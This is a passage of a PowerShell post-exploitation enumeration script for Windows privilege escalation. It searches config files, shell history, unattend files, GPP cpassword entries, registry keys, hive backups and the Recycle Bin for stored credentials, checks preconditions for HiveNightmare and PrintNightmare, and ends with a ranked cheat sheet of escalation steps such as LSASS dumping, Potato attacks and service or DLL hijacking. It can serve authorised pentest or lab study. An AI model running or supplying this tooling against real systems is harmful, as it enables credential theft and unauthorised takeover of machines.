  # 1) WEB-APP / framework config files (xampp/wamp/inetpub/htdocs) = where DB creds live. Named files only,
  #    and a pattern that catches dbpass/dbuser/$CFG->dbpass/DB_PASSWORD/hash/salt - not just literal 'password'.
  $webRoots = 'C:\xampp','C:\wamp','C:\wamp64','C:\laragon','C:\mamp','C:\bitnami','C:\inetpub','C:\Apache24','C:\tomcat','C:\htdocs','C:\www','C:\web','C:\sites'
  $cfgNames = @(
    # PHP: WordPress / Joomla / Drupal / Magento / MediaWiki / phpMyAdmin / Laravel / CI / Symfony / custom
    '*config*.php','config.inc.php','wp-config.php','configuration.php','LocalSettings.php','settings*.php',
    'db*.php','database.php','conn*.php','connection.php','secret*.php','cred*.php','env.php','parameters.php','settings.inc.php',
    # dotenv / ini / yaml / properties
    '.env*','*.env','config.ini','db*.ini','database.ini','parameters.y*ml','database.y*ml','secrets.y*ml','credentials.y*ml*','application.y*ml','application.properties',
    # .NET / Java / Node / Python / Ruby
    'web.config','appsettings*.json','config.json','local.xml','context.xml','server.xml','standalone.xml','ormconfig.json','knexfile.js','settings.py','config.py'
  )
  # match a credential KEY followed (within a few chars, to allow ['x'] / -> / spaces) by an = : or >
  # assignment - so we catch  $CFG->dbpass = 'x'  /  ['password'] = 'x'  /  DB_PASSWORD=x  /  password: x
  # but NOT the bare word "password" in a form label, lang string or admin_setting_configpassword(...) call.
  $credRe = '(?i)(db[_]?(pass|pwd|user|name|host)|password|passwd|pwd|secret|api[_-]?key|salt|hash|connectionstring|token)[^=:>\n]{0,15}[=:]'
  # ALWAYS list every app config found (you open these by hand regardless), and pull the cred lines if present.
  # -Depth keeps it to app-root configs (htdocs\app\config.php), not every plugin's settings.php deep in the tree.
  Get-ChildItem $webRoots -Recurse -Depth 5 -Force -Include $cfgNames -ErrorAction SilentlyContinue | ForEach-Object {
    Hit 'Q' "web-app config (read it): $($_.FullName)"
    Select-String -Path $_.FullName -Pattern $credRe -ErrorAction SilentlyContinue | Select-Object -First 8 |
      ForEach-Object { Note "      line $($_.LineNumber): $($_.Line.Trim())" }
  }

  # 2) files a HUMAN checks by hand - specific known spots only, listed by path (no broad scanning)
  # 2a) key / credential files in user profiles + ProgramData
  $inc = '*.kdbx','*.rdp','*.ppk','*.vnc','*.pfx','*.key','*.pem','*.ovpn','*.gpg','*.git-credentials','id_rsa','id_dsa'
  Get-ChildItem 'C:\Users','C:\ProgramData' -Recurse -Force -Include $inc -ErrorAction SilentlyContinue |
    Select-Object -ExpandProperty FullName | ForEach-Object { Hit 'Q' "key/cred file: $_" }
  # 2b) notes on Desktop / Documents / Downloads whose NAME looks like creds/notes
  Get-ChildItem 'C:\Users\*\Desktop','C:\Users\*\Documents','C:\Users\*\Downloads' -Recurse -Force -Include '*.txt','*.csv','*.xlsx','*.docx','*.one','*.rtf','*.kdbx' -ErrorAction SilentlyContinue |
    Where-Object { $_.Name -match '(?i)pass|cred|secret|login|account|vault|backup|todo|note|admin' } |
    Select-Object -ExpandProperty FullName | ForEach-Object { Hit 'Q' "note to read: $_" }
  # 2c) PowerShell console history (per user) - show only the cred-ish lines
  Get-ChildItem 'C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt' -Force -ErrorAction SilentlyContinue | ForEach-Object {
    $m = Select-String -Path $_.FullName -Pattern '(?i)password|passwd|-AsPlainText|convertto-securestring|net user |net localgroup|mysql.*-p|psql.*-W|runas|cmdkey|secret|token|-pw ' -ErrorAction SilentlyContinue | Select-Object -First 10
    Hit 'Q' "PS history: $($_.FullName)"
    $m | ForEach-Object { Note "      line $($_.LineNumber): $($_.Line.Trim())" }
  }
  # 2d) unattended-install / sysprep answer files (cleartext AdministratorPassword)
  'C:\Windows\Panther\Unattend.xml','C:\Windows\Panther\Autounattend.xml','C:\Windows\Panther\Unattend\Unattend.xml','C:\Windows\System32\Sysprep\unattend.xml','C:\Windows\System32\Sysprep\Panther\unattend.xml','C:\unattend.xml','C:\Autounattend.xml' |
    Where-Object { Test-Path $_ } | ForEach-Object {
      Hit 'Q' "unattend file: $_"
      Select-String -Path $_ -Pattern '(?i)<Password>|<Value>|AdministratorPassword|<Username>|cpassword' -ErrorAction SilentlyContinue | Select-Object -First 8 | ForEach-Object { Note "      line $($_.LineNumber): $($_.Line.Trim())" }
    }
  # 2e) Group Policy Preferences cpassword (AES-decryptable - works on a DC's SYSVOL too)
  Get-ChildItem 'C:\ProgramData\Microsoft\Group Policy\History','C:\Windows\SYSVOL' -Recurse -Force -Include Groups.xml,Services.xml,ScheduledTasks.xml,Printers.xml,Drives.xml,DataSources.xml -ErrorAction SilentlyContinue | ForEach-Object {
    $c = Select-String -Path $_.FullName -Pattern 'cpassword' -ErrorAction SilentlyContinue
    if($c){ Hit 'Q' "GPP cpassword: $($_.FullName)"; $c | Select-Object -First 4 | ForEach-Object { Note "      $($_.Line.Trim())" } }
  }
  # 2f) SAM / SYSTEM / SECURITY hive backups readable as low-priv
  'C:\Windows\Repair\SAM','C:\Windows\Repair\SYSTEM','C:\Windows\System32\config\RegBack\SAM','C:\Windows\System32\config\RegBack\SYSTEM','C:\Windows\System32\config\RegBack\SECURITY' |
    Where-Object { Test-Path $_ } | ForEach-Object { try { ([IO.File]::OpenRead($_)).Close(); Hit 'Q' "readable hive backup: $_" } catch {} }

  # 3) PowerShell transcripts + script-block logging (4104)
  Get-ChildItem $tsGlobs -Force -ErrorAction SilentlyContinue |
    Select-String -Pattern 'password|passwd|pwd|secret|convertto-securestring|-AsPlainText|api[_-]?key' -ErrorAction SilentlyContinue |
    ForEach-Object { Hit 'Q' "transcript: $($_.Path):$($_.LineNumber): $($_.Line.Trim())" }
  Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-PowerShell/Operational';Id=4104} -MaxEvents 500 -ErrorAction SilentlyContinue |
    Where-Object { $_.Message -match 'password|secret|convertto-securestring|-AsPlainText|api[_-]?key' } |
    Select-Object -First 15 | ForEach-Object { Hit 'Q' ("scriptblock(4104): " + (($_.Message -split "`n")[0]).Trim()) }

  # 4) saved PowerShell credentials (Import-Clixml -> GetNetworkCredential().Password)
  Get-ChildItem 'C:\Users' -Recurse -Force -Filter *.xml -ErrorAction SilentlyContinue |
    Select-String -Pattern 'System.Management.Automation.PSCredential' -List -ErrorAction SilentlyContinue |
    ForEach-Object { Hit 'Q' "PSCredential clixml: $($_.Path)" }

  # 5) TARGETED registry cred spots (NOT a HKLM-wide 'password' sweep - that just dumps COM class names)
  reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>$null | Select-String 'DefaultUserName|DefaultPassword|DefaultDomainName' | ForEach-Object { Hit 'Q' ("autologon: " + $_.ToString().Trim()) }
  reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s 2>$null | Select-String 'HostName|PortNumber|PublicKeyFile|ProxyUsername|ProxyPassword' | ForEach-Object { Hit 'Q' ("putty: " + $_.ToString().Trim()) }
  foreach($vk in 'HKCU\Software\TightVNC\Server','HKLM\SOFTWARE\TightVNC\Server','HKLM\SOFTWARE\RealVNC\vncserver','HKCU\Software\ORL\WinVNC3\Password'){ reg query $vk 2>$null | Select-String 'Password|Passwd' | ForEach-Object { Hit 'Q' ("vnc: $vk " + $_.ToString().Trim()) } }
  reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s 2>$null | Select-String 'community' | ForEach-Object { Hit 'Q' ("snmp: " + $_.ToString().Trim()) }

  # 6) Wi-Fi profile names (pull keys: netsh wlan show profile <SSID> key=clear)
  (netsh wlan show profiles 2>$null) | Select-String 'All User Profile' | ForEach-Object { Hit 'Q' ("wifi: " + ($_.ToString().Split(':')[-1].Trim())) }

}

# ================= DEEP: RECYCLE BIN  (Q) =================
if($Deep){
  Sec "DEEP: Recycle Bin (deleted files)"
  # Each $I* holds the original name + delete time; the matching $R* (same suffix) is the actual content.
  Get-ChildItem 'C:\$Recycle.Bin' -Force -Recurse -Filter '$I*' -ErrorAction SilentlyContinue | ForEach-Object {
    $orig = $_.FullName; $when = $null
    try {
      $b = [IO.File]::ReadAllBytes($_.FullName)
      if($b.Length -ge 28){
        $when = [DateTime]::FromFileTime([BitConverter]::ToInt64($b,16))
        if([BitConverter]::ToInt64($b,0) -eq 2){ $len=[BitConverter]::ToInt32($b,24); $orig=[Text.Encoding]::Unicode.GetString($b,28,($len*2-2)) }
        else { $orig=[Text.Encoding]::Unicode.GetString($b,24,($b.Length-26)) }
      }
    } catch {}
    $rpath = Join-Path $_.Directory.FullName ('$R' + $_.Name.Substring(2))
    Hit 'Q' ("recyclebin: " + $orig + $(if($when){" (deleted $when)"}) + "  [content: $rpath]")
  }
}

# ================= OLD CVEs  (T) =================
Sec "Old CVE preconditions"
if(((icacls C:\Windows\System32\config\SAM 2>$null) -join '') -match 'BUILTIN\\Users:\(I\)\(RX\)'){ Hit 'T' 'HiveNightmare: SAM is readable by Users' }
if((Get-Service Spooler -ErrorAction SilentlyContinue).Status -eq 'Running'){ Hit 'T' 'PrintNightmare: Spooler is running' }
if(Get-Service MozillaMaintenance -ErrorAction SilentlyContinue){ Hit 'T' 'CVE-2020-0668 vehicle: Mozilla Maintenance Service present (user-startable restart vehicle) - CVE needs box UNPATCHED since Feb 2020; verify patch level offline' }
$os = Get-CimInstance Win32_OperatingSystem
Note "OS: $($os.Caption) build $($os.BuildNumber) $($os.OSArchitecture)"
Note "Last hotfix: $((Get-HotFix | Sort-Object InstalledOn -Descending | Select-Object -First 1).InstalledOn)  (compare systeminfo vs wesng offline)"

# ================= SUMMARY =================
Sec "SUMMARY - cards to work, best-first"
$cardInfo = @{
  A='Password reuse    - spray a found password at every user'
  B='Saved creds       - runas /savecred as the saved user'
  C='SeImpersonate     - Potato -> SYSTEM'
  D='AlwaysInstallElev - msiexec /i rshell.msi -> SYSTEM'
  E='SeBackup/BackupOp - reg save SAM+SYSTEM, dump hashes'
  F='SeDebug           - dump LSASS / steal a SYSTEM token'
  G='SeTakeOwnership   - own + re-ACL a file, then read it'
  H='Service config    - repoint binPath + restart -> SYSTEM'
  I='Writable svc file - replace the exe/helper the service runs'
  J='Unquoted svc path - plant an intermediate .exe'
  K='Writable svc key  - set ImagePath -> your payload'
  L='Scheduled task    - inject the writable file it runs'
  M='Autorun/Startup   - drop payload, fires at next logon'
  N='DLL hijack        - plant the named phantom DLL'
  O='DnsAdmins         - dnscmd serverlevelplugindll'
  P='SeLoadDriver      - load Capcom.sys -> kernel'
  Q='Password hunt     - creds in files/history/registry'
  R='DPAPI             - decrypt saved blobs -> passwords (then A)'
  S='Local service     - searchsploit it / talk to it locally'
  T='Old CVE           - HiveNightmare / PrintNightmare / etc.'
}
# best-first: instant token/config wins, then privilege wins, then service/task variants, cred hunting, CVEs last
$order = 'C','D','H','I','B','A','E','F','G','P','J','K','L','M','N','O','R','Q','S','T'
$found = @($hits | Select-Object -Unique)
if($found.Count){
  Write-Host "  Found $($found.Count) vector(s) - work them top-down:" -ForegroundColor Green
  foreach($c in $order){ if($found -contains $c){ Write-Host ("  -> Card {0}  {1}" -f $c, $cardInfo[$c]) -ForegroundColor Green } }
} else {
  Write-Host "  No cheatsheet vector fired. Go to Card Q (hunt passwords), then Card T (old CVEs)." -ForegroundColor Yellow
}
